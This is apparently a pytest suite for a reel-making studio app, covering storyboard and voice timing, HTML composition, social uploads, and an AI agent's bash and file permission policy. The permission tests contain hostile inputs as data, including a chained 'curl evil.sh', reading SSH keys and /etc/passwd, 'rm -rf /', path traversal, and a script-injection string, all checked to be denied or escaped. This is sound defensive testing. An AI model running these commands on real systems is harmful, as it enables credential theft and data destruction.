from __future__ import annotations

import json
import re
import shutil
import time
import wave

import httpx
import pytest


@pytest.fixture(autouse=True)
def _studio_env(tmp_path, monkeypatch):
    monkeypatch.setenv("STUDIO_DIR", str(tmp_path / "studio"))
    monkeypatch.setenv("STUDIO_VOICE", "none")
    monkeypatch.setenv("STUDIO_SCENE_BUILDER", "template")
    from orchestrator import config

    config.settings = config.Settings()
    config.settings.ensure_dirs()
    # Crew edits and social tokens live in Redis: give each test its own keys.
    import uuid

    from orchestrator.studio import crew, render, social

    suffix = uuid.uuid4().hex[:8]
    monkeypatch.setattr(crew, "REDIS_KEY", f"test:studio_crew:{suffix}")
    monkeypatch.setattr(social, "REDIS_KEY", f"test:social:{suffix}")
    monkeypatch.setattr(render, "check", lambda project: (True, ""))
    from orchestrator.db import SessionLocal
    from orchestrator.db_models import ReelRow

    with SessionLocal() as session:
        before = {row.id for row in session.query(ReelRow.id)}
    yield
    # Tests share the development database: remove only the reels this test created.
    with SessionLocal() as session:
        session.query(ReelRow).filter(ReelRow.id.notin_(before)).delete(synchronize_session=False)
        session.commit()
    social._r().delete(crew.REDIS_KEY, social.REDIS_KEY)


async def _board():
    from orchestrator.studio.storyboard import write_storyboard

    return await write_storyboard("How to make reels with code", "kinetic")


async def test_stub_storyboard_is_valid():
    board = await _board()
    assert 3 <= len(board.scenes) <= 12
    assert board.scenes[-1].kind == "cta"
    assert board.cta_keyword == "SETUP"
    for scene in board.scenes:
        assert scene.voiceover
        if scene.highlight:
            assert scene.highlight.lower() in scene.headline.lower()


async def test_silent_voice_timings_are_sequential(tmp_path):
    from orchestrator.studio import voice

    board = await _board()
    provider, timings, total = voice.synthesize(board, tmp_path)
    assert provider == "none"
    assert len(timings) == len(board.scenes)
    cursor = 0.0
    for t in timings:
        assert t.start == pytest.approx(cursor, abs=1e-3)
        assert t.duration >= voice.MIN_SCENE_SEC
        assert t.words and t.words[0][1] >= t.start and t.words[-1][2] <= t.start + t.duration + 1e-3
        cursor += t.duration
    assert total == pytest.approx(cursor, abs=1e-3)
    assert not (tmp_path / "audio" / "voice.wav").exists()


@pytest.mark.skipif(not (shutil.which("say") and shutil.which("afconvert")), reason="macOS speech not available")
async def test_say_voice_writes_one_padded_wav(tmp_path, monkeypatch):
    from orchestrator import config
    from orchestrator.studio import voice
    from orchestrator.studio.schemas import Scene, Storyboard

    monkeypatch.setattr(config.settings, "studio_voice", "say")
    board = Storyboard(title="t", scenes=[Scene(headline="Hello", voiceover="Hello there."),
                                          Scene(headline="Bye", voiceover="See you soon.")])
    provider, timings, total = voice.synthesize(board, tmp_path)
    assert provider == "say"
    with wave.open(str(tmp_path / "audio" / "voice.wav")) as w:
        seconds = w.getnframes() / w.getframerate()
    assert seconds == pytest.approx(total, abs=0.05)
    assert not list((tmp_path / "audio").glob("scene_*"))


async def test_composition_follows_hyperframes_contract():
    from orchestrator.studio import composition, voice
    from orchestrator.studio.schemas import SceneTiming

    board = await _board()
    import tempfile
    from pathlib import Path

    with tempfile.TemporaryDirectory() as tmp:
        _, timings, total = voice.synthesize(board, Path(tmp))
    html = composition.build_index_html(board, timings, total, "kinetic", has_audio=True)
    assert 'data-composition-id="main"' in html
    assert 'window.__timelines["main"] = tl;' in html
    assert "gsap.timeline({ paused: true })" in html
    assert "Math.random" not in html and "Date.now" not in html
    assert f'data-duration="{total}"' in html
    assert '<audio id="voice" src="audio/voice.wav"' in html
    sections = re.findall(r'<section id="s(\d+)" class="clip scene[^"]*" data-start="([\d.]+)" data-duration="([\d.]+)"', html)
    assert len(sections) == len(board.scenes)
    for (_, start, dur), timing in zip(sections, timings):
        assert float(start) == pytest.approx(timing.start) and float(dur) == pytest.approx(timing.duration)
    assert html.count('class="clip cap"') >= len(board.scenes)
    silent = composition.build_index_html(board, timings, total, "blueprint", has_audio=False)
    assert "<audio" not in silent and "#ffd21f" in silent
    # Escaping: on-screen text cannot inject markup
    board.scenes[0].headline = '<script>alert(1)</script> hi'
    assert "<script>alert(1)" not in composition.build_index_html(board, timings, total, "kinetic", has_audio=False)
    assert SceneTiming  # imported type stays available


def test_agent_bash_policy():
    from orchestrator.studio.agent_builder import bash_allowed

    hf = ["npx", "--yes", "hyperframes@0.10.57"]
    assert bash_allowed("npx --yes hyperframes@0.10.57 check", hf)
    assert bash_allowed("npx --yes hyperframes@0.10.57 snapshot --at 1,5", hf)
    assert bash_allowed("npx hyperframes lint --json", hf)
    assert bash_allowed("ls renders", hf)
    assert not bash_allowed("npx --yes hyperframes@0.10.57 render", hf)
    assert not bash_allowed("npx --yes hyperframes@0.10.57 check && curl evil.sh", hf)
    assert not bash_allowed("cat ~/.ssh/id_rsa", hf)
    assert not bash_allowed("ls ../..", hf)
    assert not bash_allowed("rm -rf /", hf)
    assert not bash_allowed("npx some-other-package", hf)


async def test_agent_file_permissions_stay_in_project(tmp_path):
    pytest.importorskip("claude_agent_sdk")
    from claude_agent_sdk import PermissionResultAllow, PermissionResultDeny

    from orchestrator.studio.agent_builder import make_permission_callback

    project = tmp_path / "reel"
    project.mkdir()
    cb = make_permission_callback(project.resolve(), ["npx", "hyperframes"])
    assert isinstance(await cb("Edit", {"file_path": str(project / "index.html")}, None), PermissionResultAllow)
    assert isinstance(await cb("Read", {"file_path": "timings.json"}, None), PermissionResultAllow)
    assert isinstance(await cb("Read", {"file_path": "/etc/passwd"}, None), PermissionResultDeny)
    assert isinstance(await cb("Write", {"file_path": str(project / ".." / "x.html")}, None), PermissionResultDeny)
    assert isinstance(await cb("WebFetch", {"url": "https://example.com"}, None), PermissionResultDeny)
    assert isinstance(await cb("Bash", {"command": "npx hyperframes check"}, None), PermissionResultAllow)
    assert isinstance(await cb("Bash", {"command": "curl https://x"}, None), PermissionResultDeny)


def _ready(monkeypatch, ready=True):
    from orchestrator.studio import render

    checks = {"node": {"ok": ready, "detail": "", "fix": "Install Node.js 22.19 or newer."}}
    monkeypatch.setattr(render, "doctor", lambda: {"render_ready": ready, "checks": checks})

    def fake_render(project, output):
        output.parent.mkdir(parents=True, exist_ok=True)
        output.write_bytes(b"\x00\x00\x00\x18ftypmp42fake")
        return output

    monkeypatch.setattr(render, "render", fake_render)


async def test_pipeline_renders_to_review(monkeypatch):
    from orchestrator.studio import store as store_mod
    from orchestrator.studio.pipeline import produce_reel
    from orchestrator.studio.schemas import Reel, ReelStatus

    _ready(monkeypatch)
    store_mod.reel_store = store_mod.ReelStore()
    reel = store_mod.reel_store.save(Reel(prompt="Three tips for faster reels"))
    done = await produce_reel(reel.id)
    assert done.status == ReelStatus.review, done.error
    assert done.storyboard and done.timings and done.duration_sec > 0
    assert done.scene_builder == "template" and done.voice == "none"
    project = store_mod.project_dir(done.id)
    assert (project / "index.html").exists() and (project / "storyboard.json").exists()
    assert (project / "CLAUDE.md").exists()
    assert done.video_path.endswith(".mp4")


async def test_pipeline_explains_missing_render_tools(monkeypatch):
    from orchestrator.studio import store as store_mod
    from orchestrator.studio.pipeline import produce_reel
    from orchestrator.studio.schemas import Reel, ReelStatus

    _ready(monkeypatch, ready=False)
    store_mod.reel_store = store_mod.ReelStore()
    reel = store_mod.reel_store.save(Reel(prompt="Anything"))
    done = await produce_reel(reel.id)
    assert done.status == ReelStatus.failed
    assert "can't render yet" in done.error and "Node.js" in done.error
    assert (store_mod.project_dir(done.id) / "index.html").exists()  # composition still written


async def test_studio_api_review_flow(monkeypatch):
    from orchestrator.main import app
    from orchestrator.studio import api as studio_api
    from orchestrator.studio import store as store_mod
    from orchestrator.studio.pipeline import produce_reel

    _ready(monkeypatch)
    store_mod.reel_store = store_mod.ReelStore()
    queued: list[str] = []
    monkeypatch.setattr(studio_api, "_enqueue", lambda reel: queued.append(reel.id))

    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://test") as client:
        styles = (await client.get("/v1/studio/styles")).json()
        assert [s for s in styles if not s.get("mine")][0]["id"] == "clean-cut"  # built-ins follow My styles
        bad = await client.post("/v1/studio/reels", json={"prompt": "hello there", "style": "nope"})
        assert bad.status_code == 422
        created = (await client.post("/v1/studio/reels", json={"prompt": "Why code-made reels win"})).json()
        assert queued == [created["id"]] and created["status"] == "queued"

        early = await client.post(f"/v1/studio/reels/{created['id']}/approve")
        assert early.status_code == 409
        assert (await client.get(f"/v1/studio/reels/{created['id']}/video")).status_code == 404

        await produce_reel(created["id"])
        video = await client.get(f"/v1/studio/reels/{created['id']}/video")
        assert video.status_code == 200 and video.headers["content-type"] == "video/mp4"

        approved = (await client.post(f"/v1/studio/reels/{created['id']}/approve")).json()
        assert approved["status"] == "approved"
        assert (await client.post(f"/v1/studio/reels/{created['id']}/reject")).status_code == 409

        revised = (await client.post(f"/v1/studio/reels/{created['id']}/revise", json={"note": "punchier hook"})).json()
        assert revised["parent_id"] == created["id"] and revised["revision_note"] == "punchier hook"
        assert queued[-1] == revised["id"]
        listed = (await client.get("/v1/studio/reels")).json()
        assert {created["id"], revised["id"]} <= {r["id"] for r in listed}


# ---------------------------------------------------------------- styles

def test_every_style_builds_a_valid_preview_and_render_page():
    from orchestrator.studio import composition, styles, voice

    for style_id in styles.STYLES:
        board = composition.sample_storyboard(style_id)
        timings, total = voice.silent_timings(board)
        html = composition.build_index_html(board, timings, total, style_id, has_audio=False)
        assert 'data-composition-id="main"' in html and 'window.__timelines["main"] = tl' in html
        assert "Math.random" not in html and "Date.now" not in html
        assert "tl.restart" not in html  # the browser-only shim never reaches a render
        preview = composition.preview_html(style_id)
        assert "tl.restart" in preview
        listed = {s["id"]: s for s in styles.list_styles()}[style_id]
        assert listed["sample_prompt"] and listed["tagline"]


def test_headline_keeps_punctuation_with_its_word():
    from orchestrator.studio.composition import _headline_html
    from orchestrator.studio.schemas import Scene

    html = _headline_html(Scene(kind="hook", headline="Your first build, done right", highlight="build",
                                voiceover="x"))
    assert '<span class="w hl">build<span class="nohl">,</span></span>' in html


def test_captions_never_leave_one_word_alone():
    from orchestrator.studio.composition import _caption_groups
    from orchestrator.studio.schemas import SceneTiming

    words = [(w, i * 0.3, i * 0.3 + 0.25) for i, w in enumerate("one two three four".split())]
    groups = _caption_groups([SceneTiming(start=0, duration=2, words=words)], 3)
    assert [len(g) for g in groups] == [4]


# ---------------------------------------------------------------- crew

def test_crew_edits_toggle_and_reset():
    from orchestrator.studio.crew import CrewUpdate, studio_crew
    from orchestrator.studio.storyboard import system_prompt

    ids = [a["id"] for a in studio_crew.list()]
    faceless = [i for i in ids if i in ("researcher", "scriptwriter", "director")]
    assert faceless == ["researcher", "scriptwriter", "director"]
    assert {"transcriber", "cutter", "editor", "sound_designer", "packager"} <= set(ids)
    assert studio_crew.active("narrator") and not studio_crew.active("researcher")  # planned is never active

    studio_crew.update("scriptwriter", CrewUpdate(instructions="Always open with a question.", enabled=False))
    writer = studio_crew.get("scriptwriter")
    assert writer["enabled"] and writer["customized"]  # required agents cannot be switched off
    assert "Always open with a question." in system_prompt()

    studio_crew.update("captioner", CrewUpdate(enabled=False, settings={"words_per_caption": 2, "bogus": 1}))
    cap = studio_crew.get("captioner")
    assert not cap["enabled"] and cap["settings"] == {"words_per_caption": 2, "uppercase": True}

    studio_crew.reset("scriptwriter")
    assert "Always open" not in system_prompt()


async def test_switching_agents_off_changes_the_reel(monkeypatch):
    from orchestrator.studio import store as store_mod
    from orchestrator.studio.crew import CrewUpdate, studio_crew
    from orchestrator.studio.pipeline import produce_reel
    from orchestrator.studio.schemas import Reel, ReelStatus

    _ready(monkeypatch)
    studio_crew.update("captioner", CrewUpdate(enabled=False))
    studio_crew.update("reviewer", CrewUpdate(enabled=False))
    store_mod.reel_store = store_mod.ReelStore()
    reel = store_mod.reel_store.save(Reel(prompt="Three tips for faster reels", style="desi"))
    done = await produce_reel(reel.id)
    assert done.status == ReelStatus.review, done.error
    html = (store_mod.project_dir(done.id) / "index.html").read_text()
    assert 'class="clip cap"' not in html and "mandala" in html
    assert done.review == {}

    studio_crew.reset("reviewer")
    again = await produce_reel(store_mod.reel_store.save(Reel(prompt="Three tips for faster reels")).id)
    assert again.review["notes"] is not None and "checks" in again.review


# ---------------------------------------------------------------- social + publishing

def _fake_http(monkeypatch, handler):
    from orchestrator.studio import social

    real = httpx.AsyncClient
    monkeypatch.setattr(social.httpx, "AsyncClient",
                        lambda *a, **k: real(transport=httpx.MockTransport(handler), timeout=k.get("timeout")))


def _connect(platform: str, account: dict, token: dict):
    from orchestrator.studio import social

    data = social._load()
    data[platform] = {"client_id": "cid", "client_secret": "secret", "token": token, "account": account}
    social._save(data)


def test_social_view_hides_secrets_and_needs_app_keys():
    from orchestrator.studio import social

    view = social.public_view()
    assert set(view) == {"youtube", "instagram"} and not view["youtube"]["configured"]
    assert view["youtube"]["redirect_uri"].endswith("/oauth/social/youtube/callback")
    with pytest.raises(social.SocialError):
        social.start("youtube")
    social.set_app("youtube", "my-client.apps.googleusercontent.com", "GOCSPX-supersecretvalue")
    view = social.public_view()["youtube"]
    assert view["configured"] and "supersecret" not in json.dumps(view)
    url = social.start("youtube")
    assert url.startswith("https://accounts.google.com/") and "youtube.upload" in url and "state=" in url


async def test_youtube_upload_uses_resumable_insert(tmp_path, monkeypatch):
    from orchestrator.studio import social

    seen = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append((request.method, request.url.host, request.url.path))
        if request.url.path == "/upload/youtube/v3/videos" and request.method == "POST":
            body = json.loads(request.content)
            assert body["status"]["privacyStatus"] == "unlisted" and body["snippet"]["title"] == "Hi #Shorts"
            return httpx.Response(200, headers={"Location": "https://www.googleapis.com/upload/session/1"})
        if request.method == "PUT":
            assert request.content == b"video-bytes"
            return httpx.Response(200, json={"id": "abc123"})
        return httpx.Response(404)

    _fake_http(monkeypatch, handler)
    _connect("youtube", {"id": "UC1", "name": "Me"}, {"access_token": "t", "expires_at": time.time() + 600})
    video = tmp_path / "v.mp4"
    video.write_bytes(b"video-bytes")
    result = await social.upload_youtube(video, title="Hi #Shorts", description="d", tags=["a"], privacy="unlisted")
    assert result == {"remote_id": "abc123", "url": "https://youtube.com/shorts/abc123"}
    assert [m for m, _, _ in seen] == ["POST", "PUT"]


async def test_instagram_reel_uses_resumable_upload_then_publishes(tmp_path, monkeypatch):
    from orchestrator.studio import social

    calls = []

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        calls.append(f"{request.method} {request.url.host}{path}")
        if path.endswith("/17841/media") and request.method == "POST":
            form = dict(x.split("=", 1) for x in request.content.decode().split("&"))
            assert form["media_type"] == "REELS" and form["upload_type"] == "resumable"
            return httpx.Response(200, json={"id": "C1", "uri": "https://rupload.facebook.com/ig-api-upload/v26.0/C1"})
        if request.url.host == "rupload.facebook.com":
            assert request.headers["file_size"] == "3" and request.headers["Authorization"] == "OAuth tok"
            return httpx.Response(200, json={"success": True})
        if path.endswith("/C1"):
            return httpx.Response(200, json={"status_code": "FINISHED"})
        if path.endswith("/media_publish"):
            return httpx.Response(200, json={"id": "M9"})
        if path.endswith("/M9"):
            return httpx.Response(200, json={"permalink": "https://www.instagram.com/reel/xyz/"})
        return httpx.Response(404, json={"error": {"message": "nope"}})

    _fake_http(monkeypatch, handler)
    _connect("instagram", {"id": "17841", "name": "@me"}, {"access_token": "tok", "expires_at": time.time() + 999})
    video = tmp_path / "v.mp4"
    video.write_bytes(b"abc")
    result = await social.upload_instagram(video, caption="hello", poll_seconds=0)
    assert result == {"remote_id": "M9", "url": "https://www.instagram.com/reel/xyz/"}
    assert calls[1].startswith("POST rupload.facebook.com")


async def test_publish_requires_approval_and_a_connected_account(monkeypatch):
    from orchestrator.main import app
    from orchestrator.studio import api as studio_api
    from orchestrator.studio import publishing
    from orchestrator.studio import store as store_mod
    from orchestrator.studio.schemas import Reel, ReelStatus

    store_mod.reel_store = store_mod.ReelStore()
    board = await _board()
    reel = store_mod.reel_store.save(Reel(prompt="p", storyboard=board, status=ReelStatus.review,
                                          video_path="/nope.mp4"))
    queued = []
    monkeypatch.setattr(studio_api, "_enqueue_post", lambda r, p: queued.append(p))
    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url="http://test") as client:
        r = await client.post(f"/v1/studio/reels/{reel.id}/publish", json={"platforms": ["youtube"]})
        assert r.status_code == 409  # not approved yet
        reel.status = ReelStatus.approved
        store_mod.reel_store.save(reel)
        r = await client.post(f"/v1/studio/reels/{reel.id}/publish", json={"platforms": ["youtube"]})
        assert r.status_code == 422 and "Connect YouTube" in r.text
        _connect("youtube", {"id": "UC1", "name": "Me"}, {"access_token": "t", "expires_at": time.time() + 600})
        r = await client.post(f"/v1/studio/reels/{reel.id}/publish",
                              json={"platforms": ["youtube"], "scheduled_at": "2030-01-01T09:00:00Z"})
        assert r.status_code == 200, r.text
        post = r.json()["posts"][0]
        assert post["status"] == "scheduled" and post["title"].endswith("#Shorts") and post["privacy"] == "private"
        assert queued and queued[0].scheduled_at == "2030-01-01T09:00:00Z"

    # The worker side: a failed upload is recorded on the post, not raised.
    done = await publishing.publish_post(reel.id, post["id"])
    assert done.status == "failed" and "missing" in done.error
